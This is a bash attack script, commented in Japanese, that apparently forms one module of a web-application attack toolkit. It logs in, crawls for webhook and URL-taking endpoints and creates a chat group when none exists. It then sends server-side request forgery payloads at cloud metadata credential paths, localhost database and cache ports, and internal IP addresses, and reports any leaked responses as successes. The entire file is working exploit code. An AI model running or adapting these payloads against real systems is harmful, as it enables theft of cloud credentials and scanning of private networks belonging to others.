#!/bin/bash
# SSRF: URLを受け取るエンドポイントを発見して内部ネットワークをスキャン

source "$(dirname "$0")/common.sh"

CREDS="${ATTACKER_CREDS:-user1@example.com:password}"
EMAIL=$(echo "$CREDS" | cut -d: -f1)
PASS=$(echo "$CREDS" | cut -d: -f2-)

log "=== SSRF ==="
log "ログイン: $EMAIL"
login "$EMAIL" "$PASS" > /dev/null
sleep_delay

# Step1: クロールしてURLを受け取りそうなエンドポイントを発見
log "Step1: サイトをクロールしてURL/Webhook系エンドポイントを発見..."
if [ ! -f "$DISCOVERED_URLS" ]; then
    crawl_site
fi

# URL・Webhook系のURLを抽出
SSRF_ENDPOINTS=()
WEBHOOK_PATHS=$(find_urls_matching "(webhook|callback|url|fetch|proxy|ping|notify|hook|import)")
for path in $WEBHOOK_PATHS; do
    ok "Webhook/URL系URL発見: $path"
    SSRF_ENDPOINTS+=("$path")
done

WEBHOOK_FORMS=$(find_forms_matching "(webhook|callback|import|fetch|url|proxy)")
for action in $WEBHOOK_FORMS; do
    ok "Webhook/URL系フォーム発見: $action"
    SSRF_ENDPOINTS+=("$action")
done
sleep_delay

# Step2: フォームにurl/webhook系の入力フィールドがないか探す
log "Step2: ページ内のURL入力フィールドを探索..."
while IFS= read -r path; do
    BODY=$(get "$path")
    # type=url または name に url/webhook を含む input を探す
    URL_INPUTS=$(echo "$BODY" | grep -oiP '<input[^>]+(type=["\']?url["\']?|name=["\']?[^"\']*url[^"\']*["\']|name=["\']?[^"\']*webhook[^"\']*["\'])[^>]*>' | head -3)
    if [ -n "$URL_INPUTS" ]; then
        ok "URL入力フィールドあり: $path"
        SSRF_ENDPOINTS+=("$path")
    fi
    sleep 0.1
done < <(head -40 "$DISCOVERED_URLS" 2>/dev/null)
sleep_delay

# クロールで見つからなければよくあるパターンを試す
if [ ${#SSRF_ENDPOINTS[@]} -eq 0 ]; then
    log "クロールで未発見。Webhook系エンドポイントを直接探索..."
    # チャットグループのIDを取得してwebhook-testを試す
    CHAT_BODY=$(get "/chat")
    GROUP_IDS=$(echo "$CHAT_BODY" | grep -oP '/chat/groups/\K\d+' | sort -u | head -3)
    for gid in $GROUP_IDS; do
        SSRF_ENDPOINTS+=("/chat/groups/$gid/webhook-test")
        ok "Webhookエンドポイント候補: /chat/groups/$gid/webhook-test"
    done
    # グループがなければ作成
    if [ -z "$GROUP_IDS" ]; then
        warn "チャットグループなし。作成を試みる..."
        CSRF=$(get_csrf "/chat/groups/create")
        curl -s -o /dev/null \
            -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
            -X POST "$BASE_URL/chat/groups" \
            -d "_token=${CSRF}&name=test"
        CHAT_BODY=$(get "/chat")
        GID=$(echo "$CHAT_BODY" | grep -oP '/chat/groups/\K\d+' | head -1)
        [ -n "$GID" ] && SSRF_ENDPOINTS+=("/chat/groups/$GID/webhook-test")
    fi
fi
sleep_delay

# Step3: 発見したエンドポイントにSSRFを試行
ssrf_request() {
    local endpoint="$1" url="$2"
    # POST JSON
    curl -s -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
        -X POST "$BASE_URL$endpoint" \
        -H "Content-Type: application/json" \
        -d "{\"url\": \"$url\"}" --max-time 5 2>/dev/null
}

SSRF_TARGETS=(
    "http://169.254.169.254/latest/meta-data/"
    "http://169.254.169.254/latest/meta-data/iam/security-credentials/"
    "http://localhost:80"
    "http://localhost:3306"
    "http://localhost:6379"
    "http://localhost:9200"
    "http://127.0.0.1:22"
    "http://172.17.0.1/"
    "http://10.0.0.1/"
)

for endpoint in $(printf '%s\n' "${SSRF_ENDPOINTS[@]}" | sort -u | head -5); do
    log "SSRFターゲット: $endpoint"
    for target in "${SSRF_TARGETS[@]}"; do
        RESP=$(ssrf_request "$endpoint" "$target")
        if echo "$RESP" | grep -qiE "ami-id|instance-id|security-credentials|iam|ssh|redis|elastic|mysql"; then
            ok "!!! SSRF成功: $target → $RESP !!!"
        elif echo "$RESP" | grep -qiE "error|refused|timeout|connect"; then
            warn "接続エラー: $target → $RESP"
        else
            ok "$target → $(echo "$RESP" | head -1)"
        fi
        sleep 0.3
    done
    sleep_delay
done

log "SSRF 攻撃完了"
